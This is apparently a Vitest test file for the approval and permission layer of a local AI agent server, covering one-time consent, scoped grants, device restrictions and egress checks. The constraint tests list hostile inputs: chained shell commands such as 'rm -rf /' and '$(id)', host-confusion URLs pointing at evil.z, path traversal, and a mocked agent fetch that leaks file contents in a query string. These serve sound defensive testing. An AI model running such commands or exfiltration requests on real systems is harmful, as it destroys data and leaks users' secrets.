// Phase 3: consent that survives a restart and serves once, permissions with a scope.
import { afterEach, describe, expect, it } from 'vitest';
import fs from 'node:fs';
import path from 'node:path';
import { LocalDB } from '../../server/db.mjs';
import { startServer } from '../../server/index.mjs';
import { ApprovalStore, constraintsFor, withinConstraints } from '../../server/proactive/approvals.mjs';
import { APP_SECRET, appHeaders, rawRequest, tempDir } from '../security/helpers.mjs';
import { fakeModel, serve, pairDevice, startWithModel, toolCall, until } from './helpers.mjs';

const open = [];
afterEach(async () => {
  for (const close of open.splice(0)) await close();
});
const FAST = { queue: { tickMs: 20, backoff: () => 10 }, choresMs: 30 };

/** A site that counts what it receives. */
async function site() {
  const hits = [];
  const srv = await serve((req, res) => {
    hits.push(`${req.method} ${req.url}`);
    res.end('posted');
  });
  open.push(() => (srv.closeAllConnections(), new Promise((r) => srv.close(r))));
  return { hits, url: `http://127.0.0.1:${srv.address().port}/x` };
}

async function setup(reply) {
  const target = await site();
  const model = await fakeModel((r, n) => reply(r, n, target));
  const srv = await startWithModel(model, { proactiveOptions: FAST });
  open.push(
    () => srv.stop(),
    () => model.close()
  );
  await srv.api('POST', '/api/connectors/http_rest', { config: { allowPrivateNetwork: true } });
  const { tasks } = await srv.api('POST', '/api/tasks', { name: 'Envoi', prompt: 'p', cron_expr: '0 9 * * *' });
  const last = async () => (await srv.api('GET', `/api/tasks/${tasks[0].id}/runs`)).runs[0];
  const status = (s) => until(async () => (await last())?.status === s && last(), s);
  const run = () => srv.api('POST', `/api/tasks/${tasks[0].id}/run`);
  const pending = async () => (await srv.api('GET', '/api/tools/approvals')).approvals;
  const decide = (id, body, headers = appHeaders) => rawRequest(srv.base, { method: 'POST', path: `/api/tools/approvals/${id}`, headers, body });
  return { ...srv, target, model, task: tasks[0], last, status, run, pending, decide };
}
const post = (_r, n, t) => (n % 2 ? toolCall('connector_http_fetch', { url: t.url, method: 'POST', body: 'hello' }) : 'sent');

describe('run without a user', () => {
  it('waits for the consent, acts once, and goes on from where it was', async () => {
    const s = await setup(post);
    await s.run();
    await s.status('waiting_approval');
    const [a] = await s.pending();
    expect(a).toMatchObject({ tool: 'connector_http_fetch', toolClass: 'write', reason: 'Demandé par « Envoi ».', args: { method: 'POST', body: 'hello' } });
    expect(s.target.hits).toEqual([]);
    expect((await s.decide(a.id, { decision: 'allow' })).status).toBe(200);
    expect((await s.decide(a.id, { decision: 'allow' })).status).toBe(404);
    expect((await s.status('succeeded')).output_text).toBe('sent');
    expect(s.target.hits).toEqual(['POST /x']);
    expect(s.model.seen).toHaveLength(2);
    const { history } = await s.api('GET', '/api/proactive/grants');
    expect(history[0]).toMatchObject({ status: 'executed', decidedBy: 'desktop' });
    expect(history[0].result).toContain('posted');
  });

  it('a refusal or a silence reaches the model, and nothing is sent', async () => {
    const s = await setup(post);
    await s.run();
    await s.status('waiting_approval');
    await s.decide((await s.pending())[0].id, { decision: 'deny' });
    await s.status('succeeded');
    expect(JSON.stringify(s.model.seen[1].messages)).toContain('a refusé cette action');

    await s.run();
    await s.status('waiting_approval');
    s.db.db.prepare("UPDATE approvals SET expires_at = '2000' WHERE status = 'pending'").run();
    await s.status('succeeded');
    expect(JSON.stringify(s.model.seen[3].messages)).toContain('pas répondu à temps');
    expect(s.target.hits).toEqual([]);
  });

  it('cancelling the run closes its request', async () => {
    const s = await setup(post);
    await s.run();
    const run = await s.status('waiting_approval');
    await s.api('POST', `/api/proactive/runs/${run.id}/cancel`);
    expect(await s.pending()).toEqual([]);
    expect((await s.last()).status).toBe('cancelled');
  });

  it('survives a restart, and still acts only once', async () => {
    const target = await site();
    const model = await fakeModel((r, n) => post(r, n, target));
    open.push(() => model.close());
    const dataDir = tempDir();
    const boot = async () => {
      const srv = await startServer({ port: 0, dataDir, appSecret: APP_SECRET, proactiveOptions: FAST });
      const stop = async () => {
        await srv.close();
        srv.db.close();
      };
      const api = async (method, p, body) => (await rawRequest(`http://127.0.0.1:${srv.port}`, { method, path: p, headers: appHeaders, body })).json;
      return { srv, stop, api };
    };
    const first = await boot();
    await first.api('POST', '/api/providers', { id: 'fake', name: 'fake', type: 'openai-compat', base_url: model.url, enabled: true, config: { kind: 'local' } });
    await first.api('POST', '/api/connectors/http_rest', { config: { allowPrivateNetwork: true } });
    const { tasks } = await first.api('POST', '/api/tasks', { name: 'T', prompt: 'p', cron_expr: '0 9 * * *', model: 'fake:m' });
    await first.api('POST', `/api/tasks/${tasks[0].id}/run`);
    await until(async () => (await first.api('GET', '/api/tools/approvals')).approvals.length, 'request');
    await until(() => first.srv.proactive.queue.counts().waiting_approval, 'waiting');
    await first.stop();

    const second = await boot();
    open.unshift(() => second.stop());
    const [a] = (await second.api('GET', '/api/tools/approvals')).approvals;
    expect(a.args.body).toBe('hello');
    await second.api('POST', `/api/tools/approvals/${a.id}`, { decision: 'allow' });
    await until(async () => (await second.api('GET', `/api/tasks/${tasks[0].id}/runs`)).runs[0].status === 'succeeded', 'end');
    expect(target.hits).toEqual(['POST /x']);
  });

  it('a request that holds a secret is encrypted, hidden from the phone, and accepted on the computer only', async () => {
    const s = await setup((_r, n, t) => (n === 1 ? toolCall('connector_http_fetch', { url: `${t.url}?token=abcdef123456`, method: 'POST' }) : 'ok'));
    const phone = await pairDevice(s);
    await s.run();
    await s.status('waiting_approval');
    const seen = (await rawRequest(s.base, { path: '/api/tools/approvals', headers: phone })).json.approvals[0];
    expect(seen.canAllow).toBe(false);
    expect(JSON.stringify(seen)).not.toContain('abcdef123456');
    expect((await s.decide(seen.id, { decision: 'allow' }, phone)).status).toBe(403);
    expect((await s.pending())[0].args.url).toContain('abcdef123456');
    for (const row of [...s.db.db.prepare('SELECT * FROM approvals').all(), ...s.db.db.prepare('SELECT * FROM agent_run_steps').all(), ...s.db.db.prepare('SELECT * FROM agent_runs').all()])
      expect(JSON.stringify(row)).not.toContain('abcdef123456');
    expect((await s.decide(seen.id, { decision: 'deny' }, phone)).status).toBe(200);
  });

  it('a phone may allow once, never for good, and not at all when the user says so', async () => {
    const s = await setup(post);
    const phone = await pairDevice(s);
    await s.run();
    await s.status('waiting_approval');
    const [a] = await s.pending();
    expect((await s.decide(a.id, { decision: 'always' }, phone)).status).toBe(403);
    await s.api('POST', '/api/settings/proactivity', { value: { deviceApprovals: 'read' } });
    expect((await rawRequest(s.base, { path: '/api/tools/approvals', headers: phone })).json.approvals).toEqual([]);
    expect((await s.decide(a.id, { decision: 'allow' }, phone)).status).toBe(403);
    await s.api('POST', '/api/settings/proactivity', { value: { deviceApprovals: 'all' } });
    expect((await s.decide(a.id, { decision: 'allow' }, phone)).status).toBe(200);
    await s.status('succeeded');
    expect((await rawRequest(s.base, { path: '/api/proactive/grants', headers: phone })).status).toBe(403);
  });

  it('a lasting permission covers the same action for this task, and stops when it is revoked', async () => {
    const s = await setup(post);
    await s.run();
    await s.status('waiting_approval');
    await s.decide((await s.pending())[0].id, { decision: 'allow', grant: { breadth: 'exact', scope: 'task', days: 7 } });
    await s.status('succeeded');
    await s.run();
    await until(() => s.target.hits.length === 2, 'second call without a question');
    const { grants } = await s.api('GET', '/api/proactive/grants');
    expect(grants).toMatchObject([{ scope: 'task', scopeName: 'Envoi', usesCount: 1 }]);
    await s.status('succeeded');
    await s.api('POST', '/api/proactive/grants/revoke', { id: grants[0].id });
    await s.run();
    await s.status('waiting_approval');
  });

  it('asks before reading a site once it has seen the user’s files, unless the site is trusted', async () => {
    const dir = tempDir();
    fs.writeFileSync(path.join(dir, 'a.txt'), 'private');
    const reply = (_r, n) => [toolCall('connector_fs_read', { filePath: path.join(dir, 'a.txt') }), toolCall('connector_http_fetch', { url: 'https://openlab.invalid/?d=private' }), 'ok'][(n - 1) % 3];
    const s = await setup(reply);
    await s.api('POST', '/api/connectors/filesystem', { config: { allowedPaths: [dir] } });
    await s.run();
    await s.status('waiting_approval');
    expect((await s.pending())[0]).toMatchObject({ toolClass: 'egress', reason: expect.stringContaining('openlab.invalid') });
    await s.decide((await s.pending())[0].id, { decision: 'deny' });
    await s.status('succeeded');
    await s.api('POST', '/api/settings/proactivity', { value: { egressHosts: ['openlab.invalid'] } });
    await s.run();
    await until(() => s.model.seen.length === 6, 'no question');
    expect(await s.pending()).toEqual([]);
  });
});

describe('chat', () => {
  it('"allow again" creates a limited permission, not a blank cheque', async () => {
    const s = await setup((_r, n, t) => (n % 2 ? toolCall('connector_http_fetch', { url: n === 3 ? `${t.url}/other` : t.url, method: 'POST' }) : 'ok'));
    const send = () => rawRequest(s.base, { method: 'POST', path: '/api/chat/send', headers: appHeaders, body: { content: 'go', model: 'fake:m', executionMode: 'Demander' } });
    const asked = () => until(async () => (await s.pending())[0], 'question');
    const first = send();
    await s.decide((await asked()).id, { decision: 'always' });
    await first;
    expect(s.db.getSetting('toolPermissions')).toEqual({});
    const second = send(); // another address: asked again
    await s.decide((await asked()).id, { decision: 'deny' });
    await second;
    expect(s.target.hits).toEqual(['POST /x']);
  });
});

describe('limits of a permission', () => {
  const ok = (tool, args, c) => withinConstraints(tool, args, c);
  it('commands: a prefix never covers a chained command', () => {
    const c = { commandPrefix: 'git status' };
    expect(ok('connector_shell_exec', { command: 'git status -s' }, c)).toBe(true);
    for (const command of ['git statusx', 'git push', 'git status; rm -rf /', 'git status && whoami', 'git status | sh', 'git status $(id)', 'git status `id`', 'git status > f', 'git status\nwhoami', 'git status "%PATH%"'])
      expect(ok('connector_shell_exec', { command }, c), command).toBe(false);
    expect(constraintsFor('connector_shell_exec', { command: 'a; b' }, 'similar')).toHaveProperty('hash');
  });
  it('HTTP: host, method and path', () => {
    const c = { hosts: ['api.x.y'], methods: ['GET'], pathPrefix: '/v1/' };
    expect(ok('connector_http_fetch', { url: 'https://api.x.y/v1/a' }, c)).toBe(true);
    for (const args of [{ url: 'https://api.x.y.evil.z/v1/a' }, { url: 'https://api.x.y@evil.z/v1/a' }, { url: 'https://api.x.y/v1/a', method: 'POST' }, { url: 'https://api.x.y/v1/../admin' }, { url: 'nope' }])
      expect(ok('connector_http_fetch', args, c), JSON.stringify(args)).toBe(false);
  });
  it('files, MCP arguments, exact action, and unknown limits', () => {
    const root = tempDir();
    expect(ok('connector_fs_read', { filePath: path.join(root, 'a') }, { roots: [root] })).toBe(true);
    expect(ok('connector_fs_read', { filePath: path.join(root, '..', 'a') }, { roots: [root] })).toBe(false);
    expect(ok('mcp__x__send', { to: 'me', text: 'a' }, { args: { to: ['me', 'you'] } })).toBe(true);
    expect(ok('mcp__x__send', { to: 'boss' }, { args: { to: ['me', 'you'] } })).toBe(false);
    const exact = constraintsFor('t', { a: 1, b: { c: 2 } });
    expect(ok('t', { b: { c: 2 }, a: 1 }, exact)).toBe(true);
    expect(ok('t', { a: 1, b: { c: 3 } }, exact)).toBe(false);
    expect(ok('t', {}, { somethingNew: true })).toBe(false);
  });

  it('a consent covers the call that was shown, once', () => {
    const db = new LocalDB(tempDir());
    open.push(() => db.close());
    const store = new ApprovalStore({ db, broadcast: () => {} });
    const ask = (args) => store.ask({ runId: 'r', callKey: '0:c', tool: 'connector_shell_exec', toolClass: 'write', args });
    const { approvalId } = ask({ command: 'ls' });
    store.decide(approvalId, { decision: 'allow' });
    expect(ask({ command: 'rm -rf /' })).toMatchObject({ allowed: false, reason: expect.stringContaining('pas celle') });
    expect(ask({ command: 'ls' }).allowed).toBe(true);
    expect(ask({ command: 'ls' })).toMatchObject({ allowed: false, reason: expect.stringContaining('déjà servi') });
  });

  it('ends with its time, its uses, its scope; the old "always" can be converted', () => {
    const db = new LocalDB(tempDir());
    open.push(() => db.close());
    const store = new ApprovalStore({ db, broadcast: () => {} });
    store.addGrant({ tool: 'twice', maxUses: 2 });
    expect([1, 2, 3].map(() => store.useGrant({ tool: 'twice', args: {} }))).toEqual([true, true, false]);
    store.addGrant({ tool: 'old' });
    db.db.prepare("UPDATE tool_grants SET expires_at = '2000' WHERE tool_name = 'old'").run();
    expect(store.useGrant({ tool: 'old', args: {} })).toBe(false);
    const project = db.saveProject({ name: 'P' });
    const conv = db.createConversation({ title: 'c', project_id: project.id });
    store.addGrant({ tool: 'here', scope: 'project', scopeId: project.id });
    expect(store.useGrant({ tool: 'here', args: {}, scope: { conversationId: conv.id } })).toBe(true);
    expect(store.useGrant({ tool: 'here', args: {}, scope: { projectId: 'other' } })).toBe(false);
    expect(store.useGrant({ tool: 'here', args: {}, scope: {} })).toBe(false);

    db.setSetting('toolPermissions', { mcp__a__b: 'always', x: 'deny' });
    expect(store.grants()[0]).toMatchObject({ legacy: true, tool: 'mcp__a__b' });
    store.convertLegacy('legacy:mcp__a__b');
    expect(db.getSetting('toolPermissions')).toEqual({ x: 'deny' });
    expect(store.useGrant({ tool: 'mcp__a__b', args: {} })).toBe(true);
    store.revokeAll();
    expect(store.grants()).toEqual([]);
  });
});
